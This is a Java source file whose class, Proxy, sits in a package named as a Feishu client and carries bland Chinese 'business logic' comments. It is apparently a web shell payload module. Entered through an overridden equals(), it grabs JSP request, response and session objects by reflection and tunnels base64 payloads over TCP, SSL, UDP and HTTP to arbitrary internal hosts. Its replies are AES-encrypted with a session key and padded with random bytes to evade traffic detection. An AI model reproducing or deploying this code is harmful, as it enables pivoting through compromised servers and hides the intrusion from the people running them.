package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.ConnectException;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.SocketTimeoutException;
import java.net.URL;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import java.util.zip.GZIPInputStream;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;
import com.feishu.client.core.AppConstants;

public class Proxy {
    public static String target;
    public static String type;
    public static String payloadBody;
    private Object Request;
    private Object Response;
    private Object Session;

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                if (type.equals("TCP")) {
                    try {
                        byte[] resData = doTCP();
                        result.put("msg", base64encode(resData));
                        result.put("status", "success");
                    } catch (ConnectException e) {
                        result.put("msg", "closed");
                        result.put("status", "fail");
                    } catch (SocketTimeoutException e2) {
                        result.put("msg", "timeout");
                        result.put("status", "fail");
                    }
                } else if (type.equals("SSL")) {
                    try {
                        byte[] resData2 = doSSL();
                        result.put("msg", base64encode(resData2));
                        result.put("status", "success");
                    } catch (ConnectException e3) {
                        result.put("msg", "closed");
                        result.put("status", "fail");
                    } catch (SocketTimeoutException e4) {
                        result.put("msg", "timeout");
                        result.put("status", "fail");
                    }
                } else if (type.equals("UDP")) {
                    try {
                        byte[] resData3 = doUDP();
                        result.put("msg", base64encode(resData3));
                        result.put("status", "success");
                    } catch (SocketTimeoutException e5) {
                        result.put("msg", "closed");
                        result.put("status", "fail");
                    }
                } else if (type.equals("HTTP")) {
                    Map<String, String> headers = (Map) sessionGetAttribute(this.Session, target);
                    if (headers == null) {
                        headers = new HashMap();
                    }
                    Map<String, Object> transResultObj = sendPostRequestBinary(target, headers, base64decode(payloadBody));
                    Map<String, String> responseHeader = (Map) transResultObj.get("header");
                    for (String headerName : responseHeader.keySet()) {
                        if (headerName != null) {
                            if (headerName.equalsIgnoreCase("Set-Cookie")) {
                                headers.put("Cookie", responseHeader.get(headerName));
                            }
                        }
                    }
                    if (responseHeader.get("status").equals("200")) {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, transResultObj.get("data"));
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    }
                }
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                    return true;
                } catch (Exception e6) {
                    return true;
                }
            } catch (Exception e7) {
                e7.printStackTrace();
                result.put("msg", "exception");
                result.put("status", "fail");
                try {
                    Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write3 = so3.getClass().getMethod("write", byte[].class);
                    write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                    so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
                    return true;
                } catch (Exception e8) {
                    return true;
                }
            }
        } catch (Throwable th) {
            try {
                Object so4 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write4 = so4.getClass().getMethod("write", byte[].class);
                write4.invoke(so4, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so4.getClass().getMethod("flush", new Class[0]).invoke(so4, new Object[0]);
                so4.getClass().getMethod("close", new Class[0]).invoke(so4, new Object[0]);
            } catch (Exception e9) {
            }
            throw th;
        }
    }

    /**
     * 处理 doTCP 业务逻辑。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] doTCP() throws Exception {
        SocketChannel socketChannel = SocketChannel.open();
        socketChannel.connect(new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
        socketChannel.socket().setSoTimeout(AppConstants.DEFAULT_SOCKET_TIMEOUT_MILLIS);
        byte[] payload = base64decode(payloadBody);
        socketChannel.socket().getOutputStream().write(payload);
        socketChannel.socket().getOutputStream().flush();
        byte[] buf = new byte[10240];
        int length = socketChannel.socket().getInputStream().read(buf);
        if (length < 0) {
            throw new SocketTimeoutException("timeout");
        }
        return Arrays.copyOfRange(buf, 0, length);
    }

    /**
     * 处理 doSSL 业务逻辑。
     *
     * @return 处理后的结果数据
     */
    private byte[] doSSL() {
        String host = target.split(":")[0];
        int port = Integer.parseInt(target.split(":")[1]);
        try {
            SSLSocketFactory factory = (SSLSocketFactory) SSLSocketFactory.getDefault();
            SSLSocket socket = (SSLSocket) factory.createSocket(host, port);
            socket.startHandshake();
            DataOutputStream out = new DataOutputStream(socket.getOutputStream());
            out.write(base64decode(payloadBody));
            out.flush();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buff = new byte[1024];
            DataInputStream in = new DataInputStream(socket.getInputStream());
            for (int length = in.read(buff); length > 0; length = in.read(buff)) {
                bos.write(buff, 0, length);
            }
            out.close();
            in.close();
            bos.close();
            socket.close();
            return bos.toByteArray();
        } catch (Exception e) {
            e.printStackTrace();
            return null;
        }
    }

    /**
     * 处理 doUDP 业务逻辑。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] doUDP() throws Exception {
        byte[] payload = base64decode(payloadBody);
        DatagramSocket udpSocket = new DatagramSocket();
        udpSocket.setSoTimeout(AppConstants.DEFAULT_SOCKET_TIMEOUT_MILLIS);
        DatagramPacket sendPacket = new DatagramPacket(payload, payload.length, new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
        udpSocket.send(sendPacket);
        byte[] buf = new byte[1024];
        DatagramPacket receivePacket = new DatagramPacket(buf, buf.length);
        udpSocket.receive(receivePacket);
        int length = receivePacket.getLength();
        if (length < 0) {
            throw new Exception("error");
        }
        return Arrays.copyOfRange(buf, 0, length);
    }

    /**
     * 读取 readLine 相关数据或状态。
     *
     * @param in in 参数
     * @return 处理后的结果数据
     * @throws IOException 调用过程中发生业务处理异常时抛出
     */
    private byte[] readLine(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        while (true) {
            int c = in.read();
            if (c == -1 || c == 10 || c == 13) {
                break;
            }
            bos.write(c);
        }
        return bos.toByteArray();
    }

    /**
     * 设置 setHeader 相关数据或状态。
     *
     * @param key key 参数
     * @param value value 参数
     */
    private void setHeader(String key, String value) {
        try {
            this.Response.getClass().getMethod("setHeader", String.class, String.class).invoke(this.Response, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 发送 sendPostRequestBinary 相关数据或状态。
     *
     * @param urlPath urlPath 参数
     * @param header header 参数
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private Map<String, Object> sendPostRequestBinary(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        Map<String, Object> result = new HashMap<>();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setConnectTimeout(15000);
        conn.setUseCaches(false);
        conn.setRequestMethod("POST");
        if (header != null) {
            Object[] keys = header.keySet().toArray();
            Arrays.sort(keys);
            for (Object key : keys) {
                conn.setRequestProperty(key.toString(), header.get(key));
            }
        }
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            String encoding = conn.getContentEncoding();
            if (encoding != null) {
                if (encoding != null && encoding.equals("gzip")) {
                    GZIPInputStream gZIPInputStream = new GZIPInputStream(conn.getInputStream());
                    DataInputStream din = new DataInputStream(gZIPInputStream);
                    byte[] buffer = new byte[1024];
                    while (true) {
                        int length = din.read(buffer);
                        if (length == -1) {
                            break;
                        }
                        bos.write(buffer, 0, length);
                    }
                } else {
                    DataInputStream din2 = new DataInputStream(conn.getInputStream());
                    byte[] buffer2 = new byte[1024];
                    while (true) {
                        int length2 = din2.read(buffer2);
                        if (length2 == -1) {
                            break;
                        }
                        bos.write(buffer2, 0, length2);
                    }
                }
            } else {
                DataInputStream din3 = new DataInputStream(conn.getInputStream());
                byte[] buffer3 = new byte[1024];
                while (true) {
                    int length3 = din3.read(buffer3);
                    if (length3 == -1) {
                        break;
                    }
                    bos.write(buffer3, 0, length3);
                }
            }
            byte[] resData = bos.toByteArray();
            result.put("data", resData);
            Map<String, String> responseHeader = new HashMap<>();
            for (String key2 : conn.getHeaderFields().keySet()) {
                responseHeader.put(key2, conn.getHeaderField(key2));
            }
            responseHeader.put("status", conn.getResponseCode() + "");
            result.put("header", responseHeader);
            return result;
        }
        DataInputStream din4 = new DataInputStream(conn.getErrorStream());
        byte[] buffer4 = new byte[1024];
        while (true) {
            int length4 = din4.read(buffer4);
            if (length4 != -1) {
                bos.write(buffer4, 0, length4);
            } else {
                throw new Exception(new String(bos.toByteArray(), "GBK"));
            }
        }
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param text text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String text) throws Exception {
        String version = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version.compareTo("1.9") >= 0) {
                getClass();
                Class<?> cls = Class.forName("java.util.Base64");
                Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
                result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, text);
            } else {
                getClass();
                Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
                result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, text);
            }
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
            e.printStackTrace();
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * 获取 getHeaderNames 相关数据或状态。
     *
     * @param request request 参数
     * @return 处理后的结果数据
     */
    private Enumeration<String> getHeaderNames(Object request) {
        Enumeration<String> result = null;
        try {
            result = (Enumeration) request.getClass().getMethod("getHeaderNames", new Class[0]).invoke(request, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 获取 getHeader 相关数据或状态。
     *
     * @param request request 参数
     * @param headerName headerName 参数
     * @return 处理后的结果数据
     */
    private String getHeader(Object request, String headerName) {
        String result = null;
        try {
            result = request.getClass().getMethod("getHeader", String.class).invoke(request, headerName).toString();
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param content content 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static String base64encode(byte[] content) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, content);
        } else {
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, content);
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
